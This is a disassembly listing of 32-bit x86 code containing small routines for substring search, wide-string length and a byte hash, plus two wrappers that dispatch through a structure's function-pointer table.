0000257d: 90                         nop
0000257e: 90                         nop
0000257f: 90                         nop
00002580: 56                         push esi
00002581: 53                         push ebx
00002582: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00002586: 8b 5c 24 10                mov ebx, dword ptr [esp + 0x10]
0000258a: 85 c9                      test ecx, ecx
0000258c: 74 42                      je 0x25d0
0000258e: 85 db                      test ebx, ebx
00002590: 74 3e                      je 0x25d0
00002592: 0f b6 33                   movzx esi, byte ptr [ebx]
00002595: 89 c8                      mov eax, ecx
00002597: 89 f2                      mov edx, esi
00002599: 84 d2                      test dl, dl
0000259b: 75 06                      jne 0x25a3
0000259d: eb 2b                      jmp 0x25ca
0000259f: 90                         nop
000025a0: 83 c1 01                   add ecx, 1
000025a3: 0f b6 01                   movzx eax, byte ptr [ecx]
000025a6: 84 c0                      test al, al
000025a8: 74 26                      je 0x25d0
000025aa: 89 f2                      mov edx, esi
000025ac: 38 c2                      cmp dl, al
000025ae: 75 f0                      jne 0x25a0
000025b0: 31 c0                      xor eax, eax
000025b2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025b8: 38 14 01                   cmp byte ptr [ecx + eax], dl
000025bb: 75 e3                      jne 0x25a0
000025bd: 83 c0 01                   add eax, 1
000025c0: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
000025c4: 84 d2                      test dl, dl
000025c6: 75 f0                      jne 0x25b8
000025c8: 89 c8                      mov eax, ecx
000025ca: 5b                         pop ebx
000025cb: 5e                         pop esi
000025cc: c3                         ret
000025cd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025d0: 31 c0                      xor eax, eax
000025d2: 5b                         pop ebx
000025d3: 5e                         pop esi
000025d4: c3                         ret
000025d5: 90                         nop
000025d6: 90                         nop
000025d7: 90                         nop
000025d8: 90                         nop
000025d9: 90                         nop
000025da: 90                         nop
000025db: 90                         nop
000025dc: 90                         nop
000025dd: 90                         nop
000025de: 90                         nop
000025df: 90                         nop
000025e0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000025e4: 85 c0                      test eax, eax
000025e6: 74 08                      je 0x25f0
000025e8: e9 13 00 00 00             jmp 0x2600   ; GAS-encoding override (exact bytes)
000025ed: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025f0: 31 c0                      xor eax, eax
000025f2: c3                         ret
000025f3: 90                         nop
000025f4: 90                         nop
000025f5: 90                         nop
000025f6: 90                         nop
000025f7: 90                         nop
000025f8: 90                         nop
000025f9: 90                         nop
000025fa: 90                         nop
000025fb: 90                         nop
000025fc: 90                         nop
000025fd: 90                         nop
000025fe: 90                         nop
000025ff: 90                         nop
00002600: 66 83 38 00                cmp word ptr [eax], 0
00002604: 74 3f                      je 0x2645
00002606: 31 d2                      xor edx, edx
00002608: eb 26                      jmp 0x2630
0000260a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002610: 66 83 7c 50 04 00          cmp word ptr [eax + edx*2 + 4], 0
00002616: 8d 4a 02                   lea ecx, [edx + 2]
00002619: 74 20                      je 0x263b
0000261b: 66 83 7c 50 06 00          cmp word ptr [eax + edx*2 + 6], 0
00002621: 8d 4a 03                   lea ecx, [edx + 3]
00002624: 74 15                      je 0x263b
00002626: 83 c2 04                   add edx, 4
00002629: 66 83 3c 50 00             cmp word ptr [eax + edx*2], 0
0000262e: 74 10                      je 0x2640
00002630: 66 83 7c 50 02 00          cmp word ptr [eax + edx*2 + 2], 0
00002636: 8d 4a 01                   lea ecx, [edx + 1]
00002639: 75 d5                      jne 0x2610
0000263b: 89 c8                      mov eax, ecx
0000263d: c3                         ret
0000263e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002640: 89 d1                      mov ecx, edx
00002642: 89 c8                      mov eax, ecx
00002644: c3                         ret
00002645: 31 c9                      xor ecx, ecx
00002647: eb f2                      jmp 0x263b
00002649: 90                         nop
0000264a: 90                         nop
0000264b: 90                         nop
0000264c: 90                         nop
0000264d: 90                         nop
0000264e: 90                         nop
0000264f: 90                         nop
00002650: 0f be 44 24 08             movsx eax, byte ptr [esp + 8]
00002655: 03 44 24 04                add eax, dword ptr [esp + 4]
00002659: 89 c2                      mov edx, eax
0000265b: c1 e8 08                   shr eax, 8
0000265e: 01 d0                      add eax, edx
00002660: 89 c2                      mov edx, eax
00002662: c1 e2 07                   shl edx, 7
00002665: 31 d0                      xor eax, edx
00002667: c3                         ret
00002668: 90                         nop
00002669: 90                         nop
0000266a: 90                         nop
0000266b: 90                         nop
0000266c: 90                         nop
0000266d: 90                         nop
0000266e: 90                         nop
0000266f: 90                         nop
00002670: 0f b6 44 24 08             movzx eax, byte ptr [esp + 8]
00002675: 03 44 24 04                add eax, dword ptr [esp + 4]
00002679: 89 c2                      mov edx, eax
0000267b: c1 e8 08                   shr eax, 8
0000267e: 01 d0                      add eax, edx
00002680: 89 c2                      mov edx, eax
00002682: c1 e2 07                   shl edx, 7
00002685: 31 d0                      xor eax, edx
00002687: c3                         ret
00002688: 90                         nop
00002689: 90                         nop
0000268a: 90                         nop
0000268b: 90                         nop
0000268c: 90                         nop
0000268d: 90                         nop
0000268e: 90                         nop
0000268f: 90                         nop
00002690: 53                         push ebx
00002691: 83 ec 28                   sub esp, 0x28
00002694: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002698: e8 f3 df ff ff             call 0x690
0000269d: 85 c0                      test eax, eax
0000269f: 75 0c                      jne 0x26ad
000026a1: 0f b7 83 b8 00 00 00       movzx eax, word ptr [ebx + 0xb8]
000026a8: 66 85 c0                   test ax, ax
000026ab: 75 43                      jne 0x26f0
000026ad: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000026b1: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000026b5: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000026b9: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000026bd: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000026c1: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000026c5: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000026c9: 89 44 24 08                mov dword ptr [esp + 8], eax
000026cd: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000026d1: 89 44 24 04                mov dword ptr [esp + 4], eax
000026d5: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000026d9: 89 04 24                   mov dword ptr [esp], eax
000026dc: ff 93 9c 00 00 00          call dword ptr [ebx + 0x9c]
000026e2: 83 ec 18                   sub esp, 0x18
000026e5: 83 c4 28                   add esp, 0x28
000026e8: 5b                         pop ebx
000026e9: c3                         ret
000026ea: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000026f0: 8b 93 c4 00 00 00          mov edx, dword ptr [ebx + 0xc4]
000026f6: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000026fa: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000026fe: 89 54 24 1c                mov dword ptr [esp + 0x1c], edx
00002702: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002706: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
0000270a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000270e: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002712: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002716: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
0000271a: 89 44 24 08                mov dword ptr [esp + 8], eax
0000271e: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002722: 89 44 24 04                mov dword ptr [esp + 4], eax
00002726: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
0000272a: 89 04 24                   mov dword ptr [esp], eax
0000272d: e8 d5 d8 ff ff             call 7
00002732: 83 c4 28                   add esp, 0x28
00002735: 5b                         pop ebx
00002736: c3                         ret
00002737: 90                         nop
00002738: 90                         nop
00002739: 90                         nop
0000273a: 90                         nop
0000273b: 90                         nop
0000273c: 90                         nop
0000273d: 90                         nop
0000273e: 90                         nop
0000273f: 90                         nop
00002740: 53                         push ebx
00002741: 83 ec 28                   sub esp, 0x28
00002744: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002748: e8 43 df ff ff             call 0x690
0000274d: 85 c0                      test eax, eax
0000274f: 75 0c                      jne 0x275d
00002751: 0f b7 83 ba 00 00 00       movzx eax, word ptr [ebx + 0xba]
00002758: 66 85 c0                   test ax, ax
0000275b: 75 3b                      jne 0x2798
0000275d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002761: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002765: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002769: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000276d: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002771: 89 44 24 08                mov dword ptr [esp + 8], eax
00002775: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002779: 89 44 24 04                mov dword ptr [esp + 4], eax
0000277d: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002781: 89 04 24                   mov dword ptr [esp], eax
00002784: ff 93 a0 00 00 00          call dword ptr [ebx + 0xa0]
0000278a: 83 ec 14                   sub esp, 0x14
0000278d: 83 c4 28                   add esp, 0x28
00002790: 5b                         pop ebx
00002791: c3                         ret
00002792: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002798: 8b 93 c8 00 00 00          mov edx, dword ptr [ebx + 0xc8]
0000279e: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000027a2: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000027a6: 89 54 24 18                mov dword ptr [esp + 0x18], edx
000027aa: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000027ae: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000027b2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000027b6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000027ba: 89 44 24 08                mov dword ptr [esp + 8], eax
000027be: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000027c2: 89 44 24 04                mov dword ptr [esp + 4], eax
000027c6: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000027ca: 89 04 24                   mov dword ptr [esp], eax
000027cd: e8 3f d8 ff ff             call 0x11
000027d2: 83 c4 28                   add esp, 0x28
000027d5: 5b                         pop ebx
000027d6: c3                         ret
000027d7: 90                         nop
000027d8: 90                         nop
000027d9: 90                         nop
000027da: 90                         nop
000027db: 90                         nop
000027dc: 90                         nop
000027dd: 90                         nop
000027de: 90                         nop
000027df: 90                         nop

; --- trailing constant table at 0x27e0 (16 bytes) ---
000027e0: ff ff ff ff 00 00 00 00 ff ff ff ff 00 00 00 00
